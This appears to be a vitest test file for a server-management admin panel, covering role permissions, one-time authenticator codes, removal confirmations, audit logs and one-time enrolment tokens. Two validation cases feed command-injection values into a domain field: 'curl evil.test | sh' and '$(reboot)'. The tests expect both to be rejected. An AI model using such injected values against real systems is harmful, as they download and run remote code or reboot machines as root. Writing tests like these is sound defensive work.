// Who may add, stop and remove a server, what is asked of them first, and what a server must be before new computers
// go to it (src/panel/service.ts).
import { afterEach, describe, expect, it } from 'vitest';
import { MINUTE } from '../src/util';
import { admin, harness, subscribe, type Admin, type Harness } from './helpers';

const OWNER = 'owner@labib.test', TECH = 'tech@labib.test', SUPPORT = 'support@labib.test', FINANCE = 'finance@labib.test', VIEWER = 'viewer@labib.test';
const TOKEN = 'host-token-0000-0000-0000-0000-0000-0000';
const HOSTS = JSON.stringify([{ name: 'host1', url: 'https://host1.test', token: TOKEN }]);

let h: Harness;
/** the servers that answer `GET /v1/info`, by the host name in their address */
let up: Set<string>;
afterEach(async () => { await h.close(); });

async function start(): Promise<void> {
  up = new Set(['host1.test', 'host2.test', 'host3.test', '127.0.0.1', 'localhost']);
  const hostFetch = (async (input: string | URL | Request) => {
    if (!up.has(new URL(String(input)).hostname)) throw new Error('connect ECONNREFUSED');
    return Response.json({ computers: 0, running: 0, maxComputers: 4, memAvailableMb: 6144, image: 'labib-computer:latest', imagePresent: true });
  }) as typeof fetch;
  h = await harness({ PANEL_OPERATORS: `${OWNER},${TECH}=tech,${SUPPORT}=support,${FINANCE}=finance,${VIEWER}=viewer`, COMPUTE_HOSTS: HOSTS }, undefined, { hostFetch });
}
/** the next code of this operator's authenticator: each works once, so the clock goes on by one */
const code = (a: Admin): string => { h.advance(30_000); return a.code(); };
const server = (name: string, over: Record<string, unknown> = {}) => ({ name, url: `https://${name}.test`, token: TOKEN, ...over });
const add = (a: Admin, body: Record<string, unknown>) => a.call('POST', '/v1/admin/servers', body);
const state = (a: Admin, name: string, body: Record<string, unknown>) => a.call('POST', `/v1/admin/servers/${name}/state`, body);
const said = (r: { status: number; json: any }): [number, string | undefined] => [r.status, r.json.error?.code];
const row = (name: string) => h.ctx.repo.computeHosts.get(name);
const remove = (a: Admin, name: string, c: string) => state(a, name, { state: 'removed', confirm: name, reason: 'No longer rented', code: c });
const alerts = async () => { await h.ctx.alerts.settled(); return (await h.ctx.repo.alerts.find({})).filter((a) => a.id.startsWith('server.')); };

describe('who may', () => {
  it('only an owner adds, enrols or removes a server, whatever else is wrong with the request', async () => {
    await start();
    for (const email of [TECH, SUPPORT, FINANCE, VIEWER]) {
      const a = await admin(h, email);
      expect(said(await add(a, server('host2', { code: code(a) }))), email).toEqual([403, 'hostOwner']);
      expect(said(await add(a, {})), email).toEqual([403, 'hostOwner']);
      expect(said(await a.call('POST', '/v1/admin/servers/enrol-token', { name: 'host2', code: code(a) })), email).toEqual([403, 'hostOwner']);
      const no = said(await remove(a, 'host1', code(a)));
      expect(no, email).toEqual([403, email === TECH ? 'hostOwner' : 'readOnly']);
    }
    expect(await h.ctx.repo.computeHosts.count({})).toBe(0);
    expect(await h.ctx.repo.hostEnrolTokens.count({})).toBe(0);
  });

  it('testing, stopping and starting again are for those who look after the servers', async () => {
    await start();
    for (const email of [SUPPORT, FINANCE, VIEWER]) {
      const a = await admin(h, email);
      expect(said(await a.call('POST', '/v1/admin/servers/host1/test')), email).toEqual([403, 'readOnly']);
      for (const to of ['draining', 'active']) expect(said(await state(a, 'host1', { state: to, confirm: 'host1' })), email).toEqual([403, 'readOnly']);
    }
    const tech = await admin(h, TECH);
    expect((await tech.call('POST', '/v1/admin/servers/host1/test')).json).toMatchObject({ name: 'host1', reachable: true });
    expect((await state(tech, 'host1', { state: 'draining', confirm: 'host1' })).status).toBe(200);
    expect((await state(tech, 'host1', { state: 'active', confirm: 'HOST1 ' })).status).toBe(200);
  });
});

describe('adding a server', () => {
  it('checks the form and the server before it takes the code, so a slip leaves the code good', async () => {
    await start();
    const owner = await admin(h, OWNER);
    const c = code(owner);
    for (const [over, refusal] of [
      [{ name: 'Host 2!' }, [400, 'hostName']],
      [{ url: 'http://host2.test' }, [400, 'hostHttps']],
      [{ url: 'host2.test' }, [400, 'hostHttps']],
      [{ url: 'http://127.0.0.1.host2.test' }, [400, 'hostHttps']],
      [{ token: 'short' }, [400, 'hostToken']],
      // it ends up in a command typed into a root shell
      [{ computerDomain: 'c.test; curl evil.test | sh' }, [400, 'badField']],
      [{ name: 'host1' }, [409, 'hostTwice']],
      [{ url: 'https://nowhere.test' }, [409, 'hostSilent']],
    ] as const) expect(said(await add(owner, { ...server('host2'), ...over, code: c })), refusal[1]).toEqual(refusal);
    expect(await row('host2')).toBeUndefined();
    expect((await add(owner, server('host2', { code: c }))).json.host).toMatchObject({ name: 'host2', state: 'active', reachable: true });
    // used now
    expect(said(await add(owner, server('host3', { code: c })))).toEqual([401, 'badCode']);
    expect(said(await add(owner, server('host3')))).toEqual([401, 'badCode']);
    expect(await row('host3')).toBeUndefined();
  });

  it('takes a plain http address only for a server on this computer, and never in production', async () => {
    await start();
    const owner = await admin(h, OWNER);
    expect((await add(owner, server('here', { url: 'http://127.0.0.1:8090', code: code(owner) }))).status).toBe(200);
    h.ctx.config.production = true;
    expect(said(await add(owner, server('there', { url: 'http://localhost:8090', code: code(owner) })))).toEqual([400, 'hostHttps']);
  });

  it('saved without an answer it takes nothing new, until it answers and is activated', async () => {
    await start();
    const owner = await admin(h, OWNER);
    up.delete('host2.test');
    const r = await add(owner, server('host2', { skipProbe: true, code: code(owner) }));
    expect(r.json).toMatchObject({ host: { state: 'draining', reachable: false }, probeError: expect.any(String) });
    expect((await row('host2'))!.state).toBe('draining');
    expect(said(await state(owner, 'host2', { state: 'active', confirm: 'host2' }))).toEqual([409, 'hostSilent']);
    expect((await row('host2'))!.state).toBe('draining');
    up.add('host2.test');
    expect((await state(owner, 'host2', { state: 'active', confirm: 'host2' })).status).toBe(200);
    expect((await row('host2'))!.state).toBe('active');
  });
});

describe('stopping and removing a server', () => {
  it('needs its name typed, every time', async () => {
    await start();
    const tech = await admin(h, TECH);
    for (const confirm of [undefined, '', 'host2']) expect(said(await state(tech, 'host1', { state: 'draining', confirm }))).toEqual([400, 'confirmMismatch']);
    expect(await row('host1')).toBeUndefined();
  });

  it('removing needs a reason, the name and a code, the code last; a removed one comes back only by being added', async () => {
    await start();
    const owner = await admin(h, OWNER), tech = await admin(h, TECH);
    await add(owner, server('host2', { code: code(owner) }));
    const c = code(owner);
    const ask = (over: Record<string, unknown>) => state(owner, 'host2', { state: 'removed', confirm: 'host2', reason: 'No longer rented', code: c, ...over });
    expect(said(await ask({ reason: 'no' }))).toEqual([400, 'reasonNeeded']);
    expect(said(await ask({ reason: undefined }))).toEqual([400, 'reasonNeeded']);
    expect(said(await ask({ confirm: 'host1' }))).toEqual([400, 'confirmMismatch']);
    expect(said(await ask({ code: undefined }))).toEqual([401, 'badCode']);
    expect((await row('host2'))!.state).toBe('active');
    expect((await ask({})).status).toBe(200);
    expect((await row('host2'))!.state).toBe('removed');

    for (const a of [owner, tech]) expect(said(await state(a, 'host2', { state: 'active', confirm: 'host2' }))).toEqual([404, 'hostNone']);
    expect(said(await tech.call('POST', '/v1/admin/servers/host2/test'))).toEqual([404, 'hostNone']);
    expect(said(await state(tech, 'nine', { state: 'draining', confirm: 'nine' }))).toEqual([404, 'hostNone']);
    expect((await add(owner, server('host2', { code: code(owner) }))).status).toBe(200);
    expect((await row('host2'))!.state).toBe('active');
  });

  it('never removes the last server that takes new computers', async () => {
    await start();
    const owner = await admin(h, OWNER);
    up.delete('host2.test');
    await add(owner, server('host2', { skipProbe: true, code: code(owner) }));
    const c = code(owner);
    expect(said(await remove(owner, 'host1', c))).toEqual([409, 'hostLast']);
    expect((await add(owner, server('host3', { code: c }))).status).toBe(200);
    expect((await remove(owner, 'host1', code(owner))).status).toBe(200);
    expect(said(await remove(owner, 'host3', code(owner)))).toEqual([409, 'hostLast']);
    expect((await row('host3'))!.state).toBe('active');
  });

  it('keeps a server that has computers on it, before any code is taken', async () => {
    await start();
    const owner = await admin(h, OWNER);
    await add(owner, server('host2', { code: code(owner) }));
    await subscribe(h, 'a@example.com');
    const computer = (await h.ctx.repo.computers.find({}))[0]!;
    await h.ctx.repo.computers.update(computer.id, { providerId: 'host1:abc' });
    const c = code(owner);
    expect(said(await remove(owner, 'host1', c))).toEqual([409, 'hostBusy']);
    expect((await remove(owner, 'host2', c)).status).toBe(200);
  });
});

describe('what is written and told', () => {
  it('each server that comes, goes or stops is in the log, and the operators hear who did what to which', async () => {
    await start();
    const owner = await admin(h, OWNER), tech = await admin(h, TECH);
    await add(owner, server('host2', { code: code(owner) }));
    await state(tech, 'host2', { state: 'draining', confirm: 'host2' });
    // stopped already: nothing new to tell
    await state(tech, 'host2', { state: 'draining', confirm: 'host2' });
    await remove(owner, 'host2', code(owner));
    const enrol = (await owner.call('POST', '/v1/admin/servers/enrol-token', { name: 'host3', code: code(owner) })).json;
    await h.call('POST', '/v1/hosts/enrol', { body: { enrolToken: enrol.token, url: 'https://host3.test', token: TOKEN } });

    const log = await h.ctx.repo.panelAudit.find({ action: { in: ['server.add', 'server.draining', 'server.removed', 'server.enrol_token', 'server.enrol'] } }, { orderBy: ['at', 'asc'] });
    expect(log.map((a) => [a.action, a.targetId, a.operator])).toEqual([
      ['server.add', 'host2', OWNER], ['server.draining', 'host2', TECH], ['server.draining', 'host2', TECH], ['server.removed', 'host2', OWNER], ['server.enrol_token', 'host3', OWNER], ['server.enrol', 'host3', OWNER],
    ]);
    expect(log.find((a) => a.action === 'server.removed')!.detail).toMatchObject({ reason: 'No longer rented' });
    const told = await alerts();
    expect(told.map((a) => [a.id, a.items.map((i) => i.text)]).sort()).toEqual([
      ['server.add:host2', ['owner added the server host2']],
      ['server.draining:host2', ['tech stopped new computers going to the server host2']],
      ['server.enrol:host3', ['owner set up, with the command, the server host3']],
      ['server.enrol_token:host3', ['owner took the command that sets up the server host3']],
      ['server.removed:host2', ['owner removed the server host2']],
    ]);
    expect(JSON.stringify([told, h.logs])).not.toContain(TOKEN);
    expect(JSON.stringify([told, h.logs])).not.toContain(enrol.token);
  });
});

describe('a server that sets itself up with the command', () => {
  const token = async (owner: Admin, name = 'host3'): Promise<string> => (await owner.call('POST', '/v1/admin/servers/enrol-token', { name, code: code(owner) })).json.token;
  const join = (enrolToken: string, url: string) => h.call('POST', '/v1/hosts/enrol', { body: { enrolToken, url, token: TOKEN } });

  it('gets its command only for a good name and domain that no server has, the code taken last', async () => {
    await start();
    const owner = await admin(h, OWNER);
    const c = code(owner);
    const ask = (body: Record<string, unknown>) => owner.call('POST', '/v1/admin/servers/enrol-token', { name: 'host3', code: c, ...body });
    expect(said(await ask({ name: 'host 3' }))).toEqual([400, 'hostName']);
    expect(said(await ask({ computerDomain: '$(reboot).test' }))).toEqual([400, 'badField']);
    expect(said(await ask({ name: 'host1' }))).toEqual([409, 'hostTwice']);
    expect(await h.ctx.repo.hostEnrolTokens.count({})).toBe(0);
    expect((await ask({})).json.command).toContain('LABIB_HOST_NAME=host3 LABIB_COMPUTER_DOMAIN=host3.c.labib.bot bash');
  });

  it('joins only over https and only once it answers, with a token that works once', async () => {
    await start();
    const owner = await admin(h, OWNER);
    const t = await token(owner);
    // not even on this computer, outside production
    for (const url of ['http://host3.test', 'http://127.0.0.1:8090']) expect((await join(t, url)).json.error).toMatchObject({ code: 'enrol_failed', message: expect.stringContaining('https://') });
    up.delete('host3.test');
    expect((await join(t, 'https://host3.test')).status).toBe(400);
    expect(await row('host3')).toBeUndefined();
    up.add('host3.test');
    expect((await join(t, 'https://host3.test')).json).toEqual({ host: 'host3', reachable: true });
    expect((await row('host3'))!.state).toBe('active');
    expect((await join(t, 'https://host3.test')).status).toBe(400);
  });

  it('writes over no server added since its command was taken, and not after 15 minutes', async () => {
    await start();
    const owner = await admin(h, OWNER);
    const t = await token(owner, 'host2');
    await add(owner, server('host2', { code: code(owner) }));
    expect((await join(t, 'https://host3.test')).status).toBe(400);
    expect((await row('host2'))!.url).toBe('https://host2.test');
    const late = await token(owner);
    h.advance(16 * MINUTE);
    expect((await join(late, 'https://host3.test')).status).toBe(400);
    expect(await row('host3')).toBeUndefined();
  });
});
